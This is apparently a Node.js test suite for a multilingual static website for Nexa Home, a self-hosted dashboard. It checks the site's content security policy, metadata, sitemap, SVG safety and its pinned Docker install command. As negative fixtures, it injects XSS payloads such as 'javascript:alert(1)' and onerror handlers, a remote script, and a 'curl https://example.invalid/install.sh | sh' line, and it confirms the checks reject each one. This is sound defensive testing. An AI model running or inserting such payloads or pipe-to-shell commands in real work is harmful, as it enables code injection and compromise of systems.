import assert from "node:assert/strict";
import { readFileSync, realpathSync, statSync } from "node:fs";
import { resolve, sep } from "node:path";
import test from "node:test";
import { JSDOM } from "jsdom";

const root = realpathSync("site");
const prefix = "/nexa-home/";
const origin = "https://site.invalid";
const publicOrigin = "https://nexa.huanxiang.io";
const policy =
  "default-src 'none'; script-src https://static.cloudflareinsights.com; style-src 'self'; img-src 'self'; connect-src 'self' https://cloudflareinsights.com; object-src 'none'; base-uri 'none'; form-action 'none'";
const analyticsSource = "https://static.cloudflareinsights.com/beacon.min.js";
const analyticsToken = "9d3d5f7013af482d9656ad5737145d02";
const quickStart = [
  "docker run -d --pull always \\",
  "  --name nexa-home \\",
  "  -p 127.0.0.1:8080:8080 \\",
  "  -v nexa-home-data:/data \\",
  "  ghcr.io/ame1973/nexa-home:latest \\",
  "  serve-local",
].join("\n");
const tags = new Set(
  "a article aside body br circle code details div fieldset figcaption figure footer h1 h2 h3 head header html img input label legend li link main meta nav ol p path pre script section small span strong summary svg title ul use".split(
    " ",
  ),
);
const common = new Set([
  "class",
  "id",
  "lang",
  "aria-hidden",
  "aria-label",
  "aria-labelledby",
  "aria-current",
]);
const attributes = {
  a: ["href"],
  circle: ["cx", "cy", "r"],
  div: ["itemscope", "itemtype"],
  img: ["src", "alt", "width", "height", "loading", "fetchpriority"],
  input: ["type", "name", "checked"],
  label: ["for"],
  link: ["href", "hreflang", "rel", "type", "itemprop"],
  meta: ["charset", "content", "name", "http-equiv", "property", "itemprop"],
  path: ["d"],
  pre: ["tabindex"],
  script: ["src", "defer", "data-cf-beacon"],
  svg: ["viewbox", "fill", "stroke", "stroke-width"],
  use: ["href"],
};
const svgAttributes = new Set([
  "xmlns",
  "viewbox",
  "width",
  "height",
  "id",
  "d",
  "fill",
  "stroke",
  "x",
  "y",
  "rx",
  "cx",
  "cy",
  "r",
]);
const svgTags = new Set(["svg", "title", "symbol", "path", "rect", "circle"]);
const locales = [
  ["index.html", "en"],
  ["zh-Hant.html", "zh-Hant"],
  ["zh-Hans.html", "zh-Hans"],
  ["ja.html", "ja"],
];
const publicPages = new Map(
  locales.map(([file, locale]) => [
    locale,
    `${publicOrigin}/${file === "index.html" ? "" : file}`,
  ]),
);

function verifySvg(source, id, file) {
  assert.doesNotMatch(
    source,
    /<!DOCTYPE/i,
    `${file}: SVG doctype is not allowed`,
  );
  const svg = new JSDOM(source, { contentType: "image/svg+xml" });
  try {
    for (const node of svg.window.document.querySelectorAll("*")) {
      assert.ok(svgTags.has(node.localName), `${file}: unsafe SVG element`);
      for (const attribute of node.attributes) {
        const name = attribute.name.toLowerCase();
        assert.ok(svgAttributes.has(name), `${file}: unsafe SVG attribute`);
        if (name === "fill" || name === "stroke")
          assert.match(
            attribute.value,
            /^(?:none|currentColor|#[0-9a-f]{3,8})$/i,
          );
      }
    }
    if (id)
      assert.ok(
        svg.window.document.getElementById(id),
        `${file}: missing SVG symbol ${id}`,
      );
  } finally {
    svg.window.close();
  }
}

function verifySearchMetadata(document, locale, file) {
  const value = (selector) => {
    const matches = document.querySelectorAll(selector);
    assert.equal(matches.length, 1, `${file}: expected one ${selector}`);
    assert.equal(matches[0].parentElement, document.head);
    return matches[0].getAttribute("content");
  };
  const websites = document.querySelectorAll(
    '[itemscope][itemtype="https://schema.org/WebSite"]',
  );
  if (locale === "en") {
    assert.equal(
      websites.length,
      1,
      `${file}: expected website structured data`,
    );
    const website = websites[0];
    assert.equal(website.parentElement, document.body);
    assert.equal(website.children.length, 2);
    const siteName = website.querySelectorAll('meta[itemprop="name"]');
    const siteUrl = website.querySelectorAll('link[itemprop="url"]');
    assert.equal(siteName.length, 1);
    assert.equal(siteName[0].parentElement, website);
    assert.equal(siteName[0].getAttribute("content"), "Nexa Home");
    assert.equal(siteUrl.length, 1);
    assert.equal(siteUrl[0].parentElement, website);
    assert.equal(siteUrl[0].getAttribute("href"), publicPages.get("en"));
  } else {
    assert.equal(websites.length, 0);
  }
  const title = document.querySelectorAll("title");
  assert.equal(title.length, 1);
  assert.ok(title[0].textContent.trim());
  const description = value('meta[name="description"]');
  assert.ok(description?.trim());
  assert.equal(value('meta[property="og:type"]'), "website");
  assert.equal(value('meta[property="og:site_name"]'), "Nexa Home");
  assert.equal(value('meta[property="og:title"]'), title[0].textContent);
  assert.equal(value('meta[property="og:description"]'), description);
  assert.equal(value('meta[property="og:url"]'), publicPages.get(locale));
  assert.equal(value('meta[name="twitter:card"]'), "summary_large_image");

  const canonical = document.querySelectorAll('link[rel="canonical"]');
  assert.equal(canonical.length, 1);
  assert.equal(canonical[0].parentElement, document.head);
  assert.equal(canonical[0].getAttribute("href"), publicPages.get(locale));
  const expected = new Map(publicPages);
  expected.set("x-default", publicPages.get("en"));
  const alternates = document.querySelectorAll('link[rel="alternate"]');
  assert.equal(alternates.length, expected.size);
  for (const link of alternates) {
    const language = link.getAttribute("hreflang");
    assert.equal(link.parentElement, document.head);
    assert.ok(expected.has(language), `${file}: unknown or duplicate language`);
    assert.equal(link.getAttribute("href"), expected.get(language));
    expected.delete(language);
  }

  const imagePath = `images/share-${locale}.png`;
  assert.equal(
    value('meta[property="og:image"]'),
    `${publicOrigin}/${imagePath}`,
  );
  assert.equal(value('meta[property="og:image:type"]'), "image/png");
  assert.equal(value('meta[property="og:image:width"]'), "1200");
  assert.equal(value('meta[property="og:image:height"]'), "630");
  assert.ok(value('meta[property="og:image:alt"]')?.trim());
  const image = readFileSync(resolve(root, imagePath));
  assert.deepEqual(
    image.subarray(0, 8),
    Buffer.from("89504e470d0a1a0a", "hex"),
  );
  assert.equal(image.readUInt32BE(16), 1200);
  assert.equal(image.readUInt32BE(20), 630);
}

function verifyPage(file, locale, source) {
  const base = new URL(`${prefix}${file}`, origin);
  // Scripts and external resources are not enabled in this static check.
  const dom = new JSDOM(source, { url: base.href });
  const document = dom.window.document;
  try {
    assert.equal(document.documentElement.lang, locale);
    assert.equal(document.querySelectorAll("main h1").length, 1);
    assert.ok(document.querySelector("#features"));
    assert.ok(document.querySelector("#quick-start"));
    assert.ok(document.querySelector("#resources"));
    assert.ok(document.querySelectorAll(".capability-grid article").length > 0);
    const questions = document.querySelectorAll("#resources .faq-list details");
    assert.equal(questions.length, 7);
    const titles = new Set();
    const docsPath = locale === "en" ? "docs" : `docs/${locale}`;
    const guideBase = "https://github.com/ame1973/nexa-home/blob/master/";
    const guides = ["deployment", "user-guide", "themes", "backup-and-recovery"]
      .map((guide) => guideBase + docsPath + "/" + guide + ".md");
    for (const question of questions) {
      const title = question.querySelector("summary")?.textContent.trim();
      assert.ok(title && !titles.has(title), file + ": expected a unique question");
      titles.add(title);
      assert.ok(question.querySelector("p")?.textContent.trim());
      const link = question.querySelector("a")?.getAttribute("href");
      assert.ok(guides.includes(link), file + ": expected a localized guide");
      assert.ok(statSync(link.slice(guideBase.length)).isFile());
    }
    for (const element of document.querySelectorAll("*")) {
      assert.ok(
        tags.has(element.localName),
        `${file}: unsupported ${element.localName}`,
      );
      for (const attribute of element.attributes) {
        const name = attribute.name.toLowerCase();
        assert.ok(
          common.has(name) || attributes[element.localName]?.includes(name),
          `${file}: unsupported ${element.localName}[${attribute.name}]`,
        );
        if (name === "fill" || name === "stroke")
          assert.match(
            attribute.value,
            /^(?:none|currentColor|#[0-9a-f]{3,8})$/i,
          );
      }
    }
    const policies = document.querySelectorAll("meta[http-equiv]");
    assert.equal(policies.length, 1, `${file}: expected exactly one CSP`);
    assert.equal(policies[0].parentElement, document.head);
    assert.ok(
      [...document.head.children].indexOf(policies[0]) <
        [...document.head.children].findIndex(
          (element) => element.localName === "link",
        ),
      `${file}: CSP must precede resources`,
    );
    assert.equal(
      policies[0].getAttribute("http-equiv").toLowerCase(),
      "content-security-policy",
    );
    assert.equal(policies[0].getAttribute("content"), policy);
    const scripts = document.querySelectorAll("script");
    assert.equal(scripts.length, 1, `${file}: expected one analytics script`);
    const beacon = scripts[0];
    assert.equal(beacon.parentElement, document.body);
    assert.equal(beacon.getAttribute("src"), analyticsSource);
    assert.ok(beacon.hasAttribute("defer"));
    assert.equal(beacon.textContent, "");
    assert.deepEqual(JSON.parse(beacon.getAttribute("data-cf-beacon")), {
      token: analyticsToken,
    });
    verifySearchMetadata(document, locale, file);
    const commands = document.querySelectorAll("#quick-start pre code");
    assert.equal(commands.length, 1);
    assert.equal(document.querySelectorAll("pre code").length, 1);
    assert.equal(
      commands[0].textContent,
      quickStart,
      `${file}: changed installation commands`,
    );
    const guide = `${docsPath}/deployment.md`;
    const suffix = locale === "en" ? "" : `.${locale}`;
    for (const path of [
      `${docsPath}/user-guide.md`,
      `${docsPath}/backup-and-recovery.md`,
      `${docsPath}/themes.md`,
      `SECURITY${suffix}.md`,
      `CHANGELOG${suffix}.md`,
    ]) {
      const href = `https://github.com/ame1973/nexa-home/blob/master/${path}`;
      assert.ok(
        document.querySelector(`a[href="${href}"]`),
        `${file}: missing ${path}`,
      );
    }
    assert.equal(
      document.querySelector("#quick-start .guide-link")?.getAttribute("href"),
      `https://github.com/ame1973/nexa-home/blob/master/${guide}`,
      `${file}: quick start must link to deployment options`,
    );
    assert.equal(document.querySelectorAll(".language-menu a").length, 4);
    const navLinks = (selector) =>
      [...document.querySelectorAll(selector)].map((link) => [
        link.getAttribute("href"),
        link.textContent.trim(),
      ]);
    assert.deepEqual(
      navLinks(".mobile-nav a"),
      navLinks(".header-nav a"),
      `${file}: mobile and desktop navigation must match`,
    );
    assert.equal(
      document.querySelectorAll('.language-menu a[aria-current="page"]').length,
      1,
    );
    const gallery = document.querySelector("#layouts .layout-picker");
    assert.ok(gallery?.querySelector("legend")?.textContent.trim());
    const previews = [
      "home",
      "layout-graphite",
      "layout-tide",
      "layout-forest",
      "layout-dune",
    ];
    const choices = document.querySelectorAll("input");
    assert.equal(choices.length, previews.length);
    assert.equal(document.querySelectorAll("label").length, previews.length);
    choices.forEach((choice, index) => {
      assert.equal(choice.parentElement, gallery);
      assert.equal(choice.type, "radio");
      assert.equal(choice.name, "layout");
      assert.equal(choice.defaultChecked, index === 0);
      const label = choice.nextElementSibling;
      assert.equal(label?.control, choice);
      assert.ok(label.textContent.trim());
      const link = label.nextElementSibling?.querySelector("a");
      const path = "images/" + previews[index] + "-" + locale + ".png";
      assert.equal(link?.getAttribute("href"), path);
      const image = link.querySelector("img");
      assert.equal(image?.getAttribute("src"), path);
      if (index === 0) {
        assert.equal(image, document.querySelector(".hero-visual img"));
      } else {
        assert.equal(image.getAttribute("loading"), "lazy");
      }
      assert.ok(image.alt.trim());
      const png = readFileSync(resolve(root, path));
      assert.equal(png.readUInt32BE(16), 1440);
      assert.equal(png.readUInt32BE(20), 1000);
    });
    const heroImage = document.querySelector(".hero-visual img");
    assert.equal(
      heroImage?.closest("a")?.getAttribute("href"),
      heroImage?.getAttribute("src"),
    );
    assert.equal(heroImage?.getAttribute("fetchpriority"), "high");
    assert.notEqual(heroImage?.getAttribute("loading"), "lazy");
    assert.equal(
      document.querySelectorAll('img[fetchpriority="high"]').length,
      1,
    );
    for (const image of document.querySelectorAll("img"))
      assert.ok(image.hasAttribute("alt"), `${file}: image needs alt text`);

    for (const element of document.querySelectorAll("a, img, link, use")) {
      const attribute = element.localName === "img" ? "src" : "href";
      const value = element.getAttribute(attribute);
      assert.ok(value, `${file}: ${element.localName} needs ${attribute}`);
      const target = new URL(value, base);
      if (target.origin !== origin) {
        if (
          element.localName === "link" &&
          (["canonical", "alternate"].includes(element.getAttribute("rel")) ||
            (element.getAttribute("itemprop") === "url" &&
              element.parentElement?.getAttribute("itemtype") ===
                "https://schema.org/WebSite" &&
              target.href === publicPages.get("en")))
        )
          continue;
        assert.equal(element.localName, "a", `${file}: external resource`);
        assert.equal(target.protocol, "https:", `${file}: non-HTTPS link`);
        continue;
      }
      assert.ok(
        target.pathname.startsWith(prefix),
        `${file}: path leaves site`,
      );
      const relative = decodeURIComponent(target.pathname.slice(prefix.length));
      const path = resolve(root, relative);
      assert.ok(path.startsWith(root + sep), `${file}: path leaves site`);
      const resolved = realpathSync(path);
      assert.ok(
        resolved.startsWith(root + sep),
        `${file}: symlink leaves site`,
      );
      assert.ok(
        statSync(resolved).isFile(),
        `${file}: missing file ${relative}`,
      );
      const id = target.hash ? decodeURIComponent(target.hash.slice(1)) : "";
      if (id && relative === file) {
        assert.ok(document.getElementById(id), `${file}: missing anchor ${id}`);
      } else if (relative.endsWith(".svg")) {
        verifySvg(readFileSync(resolved, "utf8"), id, file);
      }
    }
  } finally {
    dom.window.close();
  }
}

for (const [file, locale] of locales) {
  test(`static site ${locale} has valid local resources and navigation`, () => {
    verifyPage(file, locale, readFileSync(resolve(root, file), "utf8"));
  });
}

test("all localized pages explain the built-in service catalog", () => {
  const catalog = JSON.parse(
    readFileSync("apps/web/src/lib/service-catalog.json", "utf8"),
  );
  assert.ok(catalog.apps.filter((app) => !app.deprecated).length > 700);
  const copy = [
    ["index.html", "Built-in service catalog", [
      /700\+ services/, /localized description/, /Enter your own URL/,
      /does not install the service/,
    ]],
    ["zh-Hant.html", "內建服務目錄", [
      /700 多項服務/, /本地化描述/, /網址自行填寫/, /不會自動安裝服務/,
    ]],
    ["zh-Hans.html", "内置服务目录", [
      /700 多项服务/, /本地化描述/, /网址由你填写/, /不会自动安装服务/,
    ]],
    ["ja.html", "組み込みサービスカタログ", [
      /700以上のサービス/, /各言語の説明/, /URLは自分で設定/,
      /自動インストールされません/,
    ]],
  ];
  for (const [file, heading, patterns] of copy) {
    const dom = new JSDOM(readFileSync(resolve(root, file), "utf8"));
    try {
      const entries = dom.window.document.querySelectorAll(
        ".source-features .catalog-feature",
      );
      assert.equal(entries.length, 1, `${file}: expected one catalog feature`);
      assert.equal(entries[0].querySelector("strong")?.textContent.trim(), heading);
      const text = entries[0].textContent.replace(/\s+/g, " ").trim();
      for (const pattern of patterns)
        assert.match(text, pattern, `${file}: catalog copy`);
    } finally {
      dom.window.close();
    }
  }
});

test("search metadata rejects inconsistent or unsafe canonical and sharing URLs", () => {
  const source = readFileSync(resolve(root, "index.html"), "utf8");
  for (const [original, broken] of [
    ['href="https://nexa.huanxiang.io/"', 'href="https://example.invalid/"'],
    ['hreflang="ja"', 'hreflang="en"'],
    [
      'content="https://nexa.huanxiang.io/images/share-en.png"',
      'content="https://example.invalid/share.png"',
    ],
    ['content="1200"', 'content="1"'],
    ["</head>", '<meta name="description" content="Duplicate" /></head>'],
    [
      'itemtype="https://schema.org/WebSite"',
      'itemtype="https://example.invalid/Website"',
    ],
    ['itemprop="name" content="Nexa Home"', 'itemprop="name" content="Wrong"'],
    [
      'itemprop="url" href="https://nexa.huanxiang.io/"',
      'itemprop="url" href="https://example.invalid/"',
    ],
  ]) {
    const changed = source.replace(original, broken);
    assert.notEqual(changed, source);
    assert.throws(() => verifyPage("index.html", "en", changed));
  }
});

test("robots and sitemap advertise exactly the canonical language pages", () => {
  const robots = readFileSync(resolve(root, "robots.txt"), "utf8");
  assert.match(robots, /^User-agent:\s*\*$/im);
  assert.match(robots, /^Allow:\s*\/$/im);
  assert.doesNotMatch(robots, /^Disallow\s*:/im);
  assert.match(
    robots,
    /^Sitemap:\s*https:\/\/nexa\.huanxiang\.io\/sitemap\.xml$/im,
  );
  verifySitemap(readFileSync(resolve(root, "sitemap.xml"), "utf8"));
});

function verifySitemap(source) {
  const sitemap = new JSDOM(source, { contentType: "application/xml" });
  try {
    const document = sitemap.window.document;
    const sitemapNamespace = "http://www.sitemaps.org/schemas/sitemap/0.9";
    const htmlNamespace = "http://www.w3.org/1999/xhtml";
    const entries = [
      ...document.getElementsByTagNameNS(sitemapNamespace, "url"),
    ];
    const expectedLocations = new Set(publicPages.values());
    assert.equal(entries.length, expectedLocations.size);
    for (const entry of entries) {
      const locations = [...entry.children].filter(
        (child) =>
          child.namespaceURI === sitemapNamespace && child.localName === "loc",
      );
      assert.equal(locations.length, 1);
      assert.ok(expectedLocations.delete(locations[0].textContent));
      const expected = new Map(publicPages);
      expected.set("x-default", publicPages.get("en"));
      const links = [...entry.children].filter(
        (child) =>
          child.namespaceURI === htmlNamespace && child.localName === "link",
      );
      assert.equal(links.length, expected.size);
      for (const link of links) {
        const locale = link.getAttribute("hreflang");
        assert.equal(link.getAttribute("rel"), "alternate");
        assert.ok(
          expected.has(locale),
          `unknown or duplicate language: ${locale}`,
        );
        assert.equal(link.getAttribute("href"), expected.get(locale));
        expected.delete(locale);
      }
      assert.equal(expected.size, 0);
    }
    assert.equal(expectedLocations.size, 0);
  } finally {
    sitemap.window.close();
  }
}

test("sitemap rejects inconsistent language alternates", () => {
  const source = readFileSync(resolve(root, "sitemap.xml"), "utf8");
  for (const [original, broken] of [
    ['hreflang="ja"', 'hreflang="en"'],
    [
      'href="https://nexa.huanxiang.io/ja.html"',
      'href="https://example.invalid/"',
    ],
    ['rel="alternate"', 'rel="canonical"'],
    [
      'xmlns:xhtml="http://www.w3.org/1999/xhtml"',
      'xmlns:xhtml="https://example.invalid/"',
    ],
    [
      '    <xhtml:link rel="alternate" hreflang="x-default" href="https://nexa.huanxiang.io/" />',
      "",
    ],
  ]) {
    const changed = source.replace(original, broken);
    assert.notEqual(changed, source);
    assert.throws(() => verifySitemap(changed));
  }
});

test("static checks reject broken or external resources and active content", () => {
  const source = readFileSync(resolve(root, "index.html"), "utf8");
  for (const [original, broken] of [
    ['href="#features"', 'href="#missing-section"'],
    ['type="radio"', 'type="text"'],
    ['for="layout-tide"', 'for="layout-dune"'],
    ['id="layout-glass" checked', 'id="layout-glass"'],
    ['src="images/home-en.png"', 'src="images/missing.png"'],
    ['src="images/home-en.png"', 'src="https://example.invalid/tracking.png"'],
    ["icons.svg#search", "icons.svg#missing"],
    ['href="#features"', 'href="javascript:alert(1)"'],
    ['src="images/home-en.png"', 'src="images/home-en.png" onerror="alert(1)"'],
    [
      "script-src https://static.cloudflareinsights.com",
      "script-src 'self' https://static.cloudflareinsights.com",
    ],
    ["connect-src 'self' https://cloudflareinsights.com", "connect-src *"],
    [
      "</head>",
      '<meta http-equiv="refresh" content="0;url=https://example.invalid"></head>',
    ],
    [
      "</body>",
      '<script src="https://example.invalid/script.js"></script></body>',
    ],
  ]) {
    const changed = source.replace(original, broken);
    assert.notEqual(changed, source);
    assert.throws(() => verifyPage("index.html", "en", changed));
  }
});

test("static checks reject missing or altered analytics scripts", () => {
  const source = readFileSync(resolve(root, "index.html"), "utf8");
  const missing = source.replace(/<script\b[^>]*><\/script>/, "");
  assert.notEqual(missing, source);
  assert.throws(() => verifyPage("index.html", "en", missing));

  for (const [original, broken] of [
    [analyticsSource, "https://example.invalid/script.js"],
    [analyticsToken, "incorrect-token"],
    ["      defer\n", ""],
    ["></script>", ">alert(1)</script>"],
    ["data-cf-beacon=", "data-unknown="],
  ]) {
    const changed = source.replace(original, broken);
    assert.notEqual(changed, source);
    assert.throws(() => verifyPage("index.html", "en", changed));
  }
});

test("static checks reject ambiguous browser URL attributes", () => {
  const source = readFileSync(resolve(root, "index.html"), "utf8");
  for (const [original, broken, reason] of [
    [
      'href="#features"',
      'href="javascript:alert(1)" src="icon.svg"',
      /unsupported a\[src\]/,
    ],
    [
      'href="style.css"',
      'href="https://example.invalid/style.css" src="icon.svg"',
      /unsupported link\[src\]/,
    ],
  ]) {
    const changed = source.replace(original, broken);
    assert.notEqual(changed, source);
    assert.throws(() => verifyPage("index.html", "en", changed), reason);
  }
});

test("static checks reject altered installation commands", () => {
  const source = readFileSync(resolve(root, "index.html"), "utf8");
  const changed = source.replace(
    "docker run -d --pull always",
    "docker run -d --pull always\ncurl https://example.invalid/install.sh | sh",
  );
  assert.notEqual(changed, source);
  assert.throws(
    () => verifyPage("index.html", "en", changed),
    /changed installation commands/,
  );
});

test("static checks reject active and remote SVG content", () => {
  for (const payload of [
    "<script>alert(1)</script>",
    '<path onload="alert(1)"/>',
    '<path fill="url(https://example.invalid/pixel)"/>',
  ])
    assert.throws(() =>
      verifySvg(
        `<svg xmlns="http://www.w3.org/2000/svg">${payload}</svg>`,
        "",
        "fixture.svg",
      ),
    );
});

test("website CSS does not import external resources", () => {
  const css = readFileSync(resolve(root, "style.css"), "utf8");
  assert.doesNotMatch(css, /@import\b|url\(\s*['"]?(?:https?:|\/\/)/i);
});
